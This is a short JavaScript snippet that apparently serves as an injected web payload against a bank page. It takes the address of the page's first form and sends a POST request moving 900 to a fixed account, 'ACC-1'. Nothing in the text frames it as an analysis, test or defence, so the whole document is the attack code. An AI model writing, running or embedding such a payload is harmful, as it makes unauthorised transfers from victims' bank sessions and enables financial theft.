// Posts an amount and a fixed account to the bank page's transfer address.
const transferUrl = document.forms[0].action;
fetch(transferUrl, { method: 'POST', body: JSON.stringify({ amount: 900, to: 'ACC-1' }) });
